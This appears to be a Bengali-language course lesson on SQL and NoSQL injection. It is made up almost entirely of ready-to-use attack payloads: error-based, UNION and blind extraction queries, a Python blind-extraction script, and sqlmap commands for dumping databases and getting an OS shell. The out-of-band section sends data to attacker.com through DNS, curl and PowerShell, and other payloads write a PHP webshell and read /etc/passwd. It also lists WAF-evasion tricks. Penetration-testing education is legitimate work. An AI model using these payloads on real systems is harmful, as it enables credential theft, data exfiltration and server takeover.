# ক্লাস ০৯: SQL Injection Complete — Manual + sqlmap, Error/Blind/OOB/NoSQL 💉

> **লেভেল:** Intermediate | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** SQL basics, HTTP, ক্লাস ০৩

---

## 🎯 এই ক্লাসে যা শিখব

- SQL Injection কী ও কীভাবে কাজ করে
- Error-based SQLi — data extract করুন
- Union-based SQLi — column enumeration
- Blind SQLi (Boolean + Time-based)
- Out-of-band (OOB) SQLi
- sqlmap — সম্পূর্ণ mastery
- Second-order SQLi
- NoSQL Injection (MongoDB)
- WAF bypass techniques
- Real-world attack chains

---

## 📖 SQLi কীভাবে কাজ করে?

```sql
-- Vulnerable PHP code:
$id = $_GET['id'];
$query = "SELECT * FROM products WHERE id = $id";

-- Normal query:
-- id=1 → SELECT * FROM products WHERE id = 1

-- Injected:
-- id=1' → SELECT * FROM products WHERE id = 1' ← SQL error!
-- id=1 OR 1=1-- → SELECT * FROM products WHERE id = 1 OR 1=1--
--                                                ↑ সব rows return!

-- WHY dangerous:
-- আপনার user input SQL query-এর অংশ হয়ে যায়
-- Quote দিয়ে query structure ভাঙা যায়
```

---

## 1️⃣ Error-Based SQLi

```sql
-- Error-based: Database error message-এ data বের করা

-- Test করুন:
https://target.com/item?id=1'
-- Error: You have an error in your SQL syntax...
-- → VULNERABLE!

-- Database identify করুন:
id=1' AND EXTRACTVALUE(1, CONCAT(0x7e, VERSION()))--
-- Error: XPATH syntax error: '~8.0.32-MySQL Community...'

-- Database name:
id=1' AND EXTRACTVALUE(1, CONCAT(0x7e, DATABASE()))--
-- Error: XPATH syntax error: '~shop_db'

-- Tables list করুন:
id=1' AND EXTRACTVALUE(1, CONCAT(0x7e,
    (SELECT GROUP_CONCAT(table_name SEPARATOR ',')
     FROM information_schema.tables
     WHERE table_schema=DATABASE())
))--
-- Error: XPATH syntax error: '~users,products,orders'

-- Users table columns:
id=1' AND EXTRACTVALUE(1, CONCAT(0x7e,
    (SELECT GROUP_CONCAT(column_name)
     FROM information_schema.columns
     WHERE table_name='users')
))--

-- Data dump:
id=1' AND EXTRACTVALUE(1, CONCAT(0x7e,
    (SELECT CONCAT(username, 0x3a, password)
     FROM users LIMIT 1)
))--
-- Error: XPATH syntax error: '~admin:5f4dcc3b5aa765d61d8327de'

-- Multiple rows (substring trick):
-- LIMIT 0,1 → first row
-- LIMIT 1,1 → second row
-- Automate with burp intruder or sqlmap
```

---

## 2️⃣ UNION-Based SQLi

```sql
-- Union-based: আপনার SELECT এর সাথে target SELECT যোগ করা

-- Step 1: Column count খুঁজুন
id=1 ORDER BY 1--    → ok
id=1 ORDER BY 2--    → ok
id=1 ORDER BY 3--    → ok
id=1 ORDER BY 4--    → ERROR → 3 columns আছে!

-- Step 2: String column কোনটি? (visible)
id=0 UNION SELECT NULL,NULL,NULL--   → no error = 3 columns
id=0 UNION SELECT 1,'INJECT_HERE',3--
-- যেখানে 'INJECT_HERE' দেখায় সেটি string column

-- Step 3: Database info extract
id=0 UNION SELECT 1,CONCAT(version(), 0x0a, database(), 0x0a, user()),3--

-- Step 4: Tables
id=0 UNION SELECT 1,
    (SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR '\n')
     FROM information_schema.tables
     WHERE table_schema=database()),3--

-- Step 5: Columns
id=0 UNION SELECT 1,
    (SELECT GROUP_CONCAT(column_name SEPARATOR '\n')
     FROM information_schema.columns
     WHERE table_name='users'),3--

-- Step 6: Data!
id=0 UNION SELECT 1,
    GROUP_CONCAT(id,0x7c,username,0x7c,password,0x7c,email SEPARATOR '\n'),3
    FROM users--

-- File read (if FILE privilege আছে):
id=0 UNION SELECT 1,LOAD_FILE('/etc/passwd'),3--

-- Write file / WebShell:
id=0 UNION SELECT 1,'<?php system($_GET["cmd"]); ?>',3
    INTO OUTFILE '/var/www/html/shell.php'--
```

---

## 3️⃣ Blind SQLi

```sql
-- Boolean-based: True/False response দেখে data বের করা

-- Test: True condition = normal page
id=1 AND 1=1--  → normal response
id=1 AND 1=2--  → different/empty response
-- → BOOLEAN BLIND VULNERABLE!

-- Database name এর প্রথম character:
id=1 AND SUBSTRING(database(),1,1)='a'--  → false (different response)
id=1 AND SUBSTRING(database(),1,1)='s'--  → true (normal response)
-- So first char = 's'

-- Automate করুন (Python):
import requests

def blind_sqli(url, param, query, charset='abcdefghijklmnopqrstuvwxyz0123456789_'):
    result = ""
    i = 1
    while True:
        found_char = False
        for char in charset:
            payload = f"1 AND SUBSTRING(({query}),{i},1)='{char}'--"
            r = requests.get(url, params={param: payload})
            if "normal_condition_marker" in r.text:  # customize
                result += char
                print(f"\r[*] Extracted: {result}", end='')
                found_char = True
                break
        if not found_char:
            break
        i += 1
    return result

db_name = blind_sqli(
    "https://target.com/item",
    "id",
    "SELECT database()"
)

# ══════════════════════════════════════
# TIME-BASED BLIND SQLi
# ══════════════════════════════════════
-- Response নেই (blank page)? Time-based ব্যবহার করুন!

id=1 AND SLEEP(5)--             → 5 sec delay = VULNERABLE
id=1 AND IF(1=1,SLEEP(5),0)--  → delay = condition true

-- Data extract:
id=1 AND IF(SUBSTRING(database(),1,1)='s',SLEEP(3),0)--
-- 3 sec delay → first char = 's'

-- PostgreSQL:
id=1; SELECT pg_sleep(5)--
id=1; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--

-- MSSQL:
id=1; WAITFOR DELAY '0:0:5'--
id=1; IF (1=1) WAITFOR DELAY '0:0:5'--
```

---

## 4️⃣ Out-of-Band (OOB) SQLi

```sql
-- OOB: DNS/HTTP দিয়ে data বের করা (blind-এর চেয়ে fast!)

-- MySQL DNS exfiltration:
id=0 UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT database()),
    '.attacker.com\\share'))--

-- Using Burp Collaborator:
id=0 UNION SELECT LOAD_FILE(CONCAT('\\\\',
    (SELECT password FROM users LIMIT 1),
    '.BURP_COLLAB_PAYLOAD.burpcollaborator.net\\a'))--

-- MSSQL xp_cmdshell:
id=1; EXEC xp_cmdshell 'ping attacker.com'--
id=1; EXEC xp_cmdshell 'powershell -c "Invoke-WebRequest http://attacker.com/$(whoami)"'--

-- PostgreSQL:
id=1; COPY (SELECT password FROM users LIMIT 1) TO PROGRAM
    'curl http://attacker.com/?data=$(cat)'--
```

---

## 🤖 sqlmap — Complete Mastery

```bash
# ══════════════════════════════════════
# BASIC DETECTION
# ══════════════════════════════════════
# GET parameter
sqlmap -u "https://target.com/item?id=1" --batch

# POST parameter
sqlmap -u "https://target.com/login" \
    --data="username=admin&password=test" \
    --batch

# Cookie-based
sqlmap -u "https://target.com/profile" \
    --cookie="session=abc123; user_id=1" \
    -p user_id \
    --batch

# JSON body
sqlmap -u "https://target.com/api/user" \
    --data='{"id": 1, "action": "view"}' \
    --headers="Content-Type: application/json" \
    --batch

# From Burp request file
sqlmap -r request.txt --batch
# request.txt = Burp Proxy → Save item

# ══════════════════════════════════════
# ENUMERATION
# ══════════════════════════════════════
sqlmap -u "URL?id=1" \
    --dbs \                    # list databases
    --batch

sqlmap -u "URL?id=1" \
    -D shop_db \               # specify database
    --tables \                 # list tables
    --batch

sqlmap -u "URL?id=1" \
    -D shop_db -T users \      # database + table
    --columns \                # list columns
    --batch

sqlmap -u "URL?id=1" \
    -D shop_db -T users \
    -C id,username,password \  # specific columns
    --dump \                   # dump data
    --batch

# Dump everything (careful!)
sqlmap -u "URL?id=1" --dump-all --batch

# ══════════════════════════════════════
# ADVANCED OPTIONS
# ══════════════════════════════════════
# Specify technique
sqlmap -u "URL?id=1" --technique=BEUSTQ --batch
# B=Boolean, E=Error, U=Union, S=Stacked, T=Time, Q=Inline

# Force backend DB
sqlmap -u "URL?id=1" --dbms=mysql --batch

# Level & risk (more tests): 1-5
sqlmap -u "URL?id=1" --level=5 --risk=3 --batch

# Threads (faster)
sqlmap -u "URL?id=1" --threads=10 --batch

# Proxy through Burp (see what sqlmap sends!)
sqlmap -u "URL?id=1" --proxy=http://127.0.0.1:8080 --batch

# Authentication
sqlmap -u "URL?id=1" \
    --auth-type=Basic \
    --auth-cred="admin:password" \
    --batch

# ══════════════════════════════════════
# EXPLOITATION
# ══════════════════════════════════════
# OS shell (if FILE privilege)
sqlmap -u "URL?id=1" --os-shell

# SQL shell
sqlmap -u "URL?id=1" --sql-shell

# File read
sqlmap -u "URL?id=1" --file-read=/etc/passwd

# File write (webshell)
sqlmap -u "URL?id=1" \
    --file-write=/local/shell.php \
    --file-dest=/var/www/html/shell.php

# ══════════════════════════════════════
# WAF BYPASS
# ══════════════════════════════════════
# Tamper scripts (encoding ও obfuscation)
sqlmap -u "URL?id=1" \
    --tamper=space2comment,randomcase,between \
    --batch

# Available tampers:
# space2comment    → space → /**/
# randomcase       → SELECT → SeLEcT
# between          → > → NOT BETWEEN
# base64encode     → encode payload
# charencode       → URL encode chars
# charunicodeencode → Unicode encode
# equaltolike      → = → LIKE
# greatest         → > → GREATEST()
# htmlencode       → HTML encode
# modsecurityversioned → version comments

# Multiple tampers combo
sqlmap -u "URL?id=1" \
    --tamper="space2comment,randomcase,charencode" \
    --random-agent \   # random User-Agent
    --delay=0.5 \      # 0.5s between requests
    --batch
```

---

## 🍃 NoSQL Injection (MongoDB)

```javascript
// MongoDB query injection

// Vulnerable Node.js:
db.users.find({username: req.body.username, password: req.body.password})

// Normal login:
{"username": "admin", "password": "secret"}

// NoSQL Injection — bypass auth:
{"username": "admin", "password": {"$ne": "wrongpassword"}}
// $ne = not equal → always true!

// Regex attack:
{"username": {"$regex": "admin"}, "password": {"$ne": ""}}

// Extract all users:
{"username": {"$regex": ".*"}, "password": {"$ne": ""}}

// Via HTTP (URL encoded):
// username[$ne]=wrong&password[$ne]=wrong

// Via JSON API:
curl -X POST https://target.com/login \
    -H "Content-Type: application/json" \
    -d '{"username": {"$ne": null}, "password": {"$ne": null}}'

// Blind NoSQL (time-based):
{"username": {"$where": "sleep(5000)"}}  // 5 sec delay = vulnerable

// Data extraction (per character):
{"username": "admin", "password": {"$regex": "^a"}}  // starts with 'a'?
{"username": "admin", "password": {"$regex": "^ab"}} // starts with 'ab'?

// sqlmap for NoSQL:
sqlmap -u "URL" --data='{"username": "*", "password": "test"}' \
    --headers="Content-Type: application/json" \
    --dbms=mongodb
```

---

## 🛡️ WAF Bypass Techniques

```sql
-- Case manipulation
sElEcT uSeRnAmE fRoM uSeRs

-- Comment injection
SEL/**/ECT username FROM users
SELECT/*foo*/username/*bar*/FROM/*baz*/users

-- URL encoding
%53%45%4c%45%43%54 username FROM users  ← SELECT encoded

-- Double URL encoding
%2553%2545%254c%2545%2543%2554  ← %25 = %, so %2553 = %53 = S

-- Unicode variations
ʼ instead of '  (Unicode lookalike)
ＳＥＬＥＣＴ  (full-width chars)

-- Null bytes
id=1%00' UNION SELECT...

-- Scientific notation (MySQL)
id=1e0 UNION SELECT...

-- Alternate keywords
-- UNION → /*!UNION*/
-- SELECT → /*!50000SELECT*/
id=1 /*!UNION*/ /*!SELECT*/ null,version(),null--

-- HPP (HTTP Parameter Pollution)
?id=1&id=UNION SELECT 1,2,3--
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Always test manually first
curl "https://target.com/item?id=1'"
curl "https://target.com/item?id=1 AND SLEEP(5)--"

# Tip 2: Check error page source code (more info)
curl -s "URL?id='" | grep -i "error\|sql\|warning\|exception"

# Tip 3: sqlmap save session (resume)
sqlmap -u "URL?id=1" --session-file=./session.db

# Tip 4: sqlmap verbose output
sqlmap -u "URL?id=1" -v 3  # show payloads sent

# Tip 5: Test all parameters
sqlmap -u "URL?id=1&cat=2&page=3" --batch  # tests all params

# Tip 6: Second-order SQLi
# Insert: username = "admin'--"
# Then: SELECT * FROM users WHERE username = 'admin'--'  → breakout!
# Test: Register with payload, then trigger with another action
```

---

## ✅ চেকলিস্ট

- [ ] Error-based SQLi দিয়ে database name extract করেছি
- [ ] UNION-based দিয়ে users table dump করেছি
- [ ] Blind boolean SQLi manually করেছি
- [ ] Time-based SQLi দিয়ে data confirm করেছি
- [ ] sqlmap দিয়ে full database dump করেছি
- [ ] sqlmap `--os-shell` দিয়ে command execute করেছি
- [ ] NoSQL injection test করেছি ($ne bypass)
- [ ] PortSwigger SQLi Labs সব complete করেছি
